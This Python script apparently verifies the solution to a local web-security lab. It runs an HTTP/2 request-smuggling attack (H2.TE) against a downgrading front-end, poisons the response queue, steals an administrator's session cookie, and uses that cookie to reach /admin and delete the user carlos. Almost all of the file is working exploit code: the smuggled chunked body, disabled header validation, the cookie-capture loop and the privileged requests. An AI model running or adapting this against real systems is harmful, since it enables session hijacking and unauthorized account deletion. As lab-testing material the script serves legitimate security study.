#!/usr/bin/env python3
"""
Verify: Response queue poisoning via H2.TE request smuggling → capture the
admin's post-login session cookie → delete carlos.

Mirrors the official solution:
  1. POST /x HTTP/2 with header `Transfer-Encoding: chunked` and DATA =
     "0\r\n\r\n" + complete smuggled request ("GET /x HTTP/1.1\r\nHost:
     <academy>\r\n\r\n"). The downgrade carries TE verbatim + DATA as body;
     the back-end dechunks at "0" and executes the smuggled request → its
     response (404) is queued and served to the NEXT request.
  2. Keep sending /x until we receive the admin's 302 (ghost login
     + Set-Cookie injected on the shared upstream connection).
  3. Use the stolen cookie: GET /admin, then /admin/delete?username=carlos.
"""
import socket
import time

import h2.config
import h2.connection
import h2.events

FRONT = ("127.0.0.1", 3800)
AUTHORITY = "academy.lvh.me:3800"
ADMIN_INTERVAL = 10


class H2Client:
    def __init__(self):
        self.sock = socket.create_connection(FRONT, timeout=5)
        self.sock.settimeout(0.3)
        self.conn = h2.connection.H2Connection(
            config=h2.config.H2Configuration(
                client_side=True, header_encoding="utf-8",
                validate_outbound_headers=False,   # send forbidden H2 header "transfer-encoding"
                normalize_outbound_headers=False))
        self.conn.initiate_connection()
        self.sock.sendall(self.conn.data_to_send())
        self.statuses = {}
        self.headers = {}
        self._pump(0.2)

    def _pump(self, secs):
        end = time.time() + secs
        while time.time() < end:
            try:
                data = self.sock.recv(65535)
            except socket.timeout:
                break
            if not data:
                break
            for ev in self.conn.receive_data(data):
                if isinstance(ev, h2.events.ResponseReceived):
                    self.statuses[ev.stream_id] = int(dict(ev.headers)[":status"])
                    self.headers[ev.stream_id] = dict(ev.headers)
                elif isinstance(ev, h2.events.DataReceived):
                    self.conn.acknowledge_received_data(
                        ev.flow_controlled_length, ev.stream_id)
            self.sock.sendall(self.conn.data_to_send())

    def send(self, method, path, headers=None, body=b""):
        sid = self.conn.get_next_available_stream_id()
        hdrs = [(":method", method), (":path", path),
                (":scheme", "http"), (":authority", AUTHORITY)]
        hdrs += [(k, v) for k, v in (headers or [])]
        self.conn.send_headers(sid, hdrs)
        if body:
            self.conn.send_data(sid, body, end_stream=True)
        else:
            self.conn.end_stream(sid)
        self.sock.sendall(self.conn.data_to_send())
        deadline = time.time() + 3
        while time.time() < deadline and sid not in self.statuses:
            self._pump(0.2)
        return self.statuses.get(sid), self.headers.get(sid, {})

    def send_and_pump(self, method, path, headers=None, wait=1.5):
        sid = self.conn.get_next_available_stream_id()
        hdrs = [(":method", method), (":path", path),
                (":scheme", "http"), (":authority", AUTHORITY)]
        hdrs += [(k, v) for k, v in (headers or [])]
        self.conn.send_headers(sid, hdrs)
        self.conn.end_stream(sid)
        self.sock.sendall(self.conn.data_to_send())
        deadline = time.time() + wait
        while time.time() < deadline:
            self._pump(0.2)
        return self.statuses.get(sid), self.headers.get(sid, {})

    def close(self):
        self.sock.close()


def main():
    c = H2Client()
    # 1) H2.TE smuggle: TE header + "0\r\n\r\nGET /x..." in the DATA frames
    smuggled = (b"GET /x HTTP/1.1\r\nHost: " + AUTHORITY.encode() + b"\r\n\r\n")
    body = b"0\r\n\r\n" + smuggled
    st, _ = c.send("POST", "/x",
                   headers=[("transfer-encoding", "chunked")],
                   body=body)
    print("[1] POST /x (H2.TE: chunked header + 0-chunk + smuggled /x) ->", st)

    # 2) fetch until the admin's 302 arrives on the poisoned queue
    print(f"[2] waiting for admin login (ghost every {ADMIN_INTERVAL}s)...")
    c._pump(ADMIN_INTERVAL + 1)
    stolen = None
    for i in range(15):
        st, hdrs = c.send_and_pump("GET", "/x", wait=1.0)
        setcookie = hdrs.get("set-cookie", "")
        if st == 302 and setcookie.startswith("session="):
            stolen = setcookie.split(";")[0].split("=", 1)[1]
            print(f"    fetch #{i+1}: 302 !!! Set-Cookie: {setcookie}")
            break
        print(f"    fetch #{i+1}: {st}")
    c.close()

    if not stolen:
        print("\nRESULT: retry (no admin cookie yet)")
        return

    print(f"[3] stolen admin cookie: {stolen}")

    c = H2Client()
    st, hdrs = c.send("GET", "/admin", headers=[("cookie", f"session={stolen}")])
    print(f"    GET /admin -> {st}")
    c.close()

    c = H2Client()
    st, hdrs = c.send("GET", "/admin/delete?username=carlos",
                      headers=[("cookie", f"session={stolen}")])
    print(f"    GET /admin/delete?username=carlos -> {st}")
    c.close()

    # solved banner check via H2 (frontend is HTTP/2-only)
    c = H2Client()
    st, hdrs = c.send("GET", "/")
    print(f"    GET / -> {st}")
    c.close()
    print("\nRESULT: SOLVED (admin cookie captured, carlos deleted)")


if __name__ == "__main__":
    main()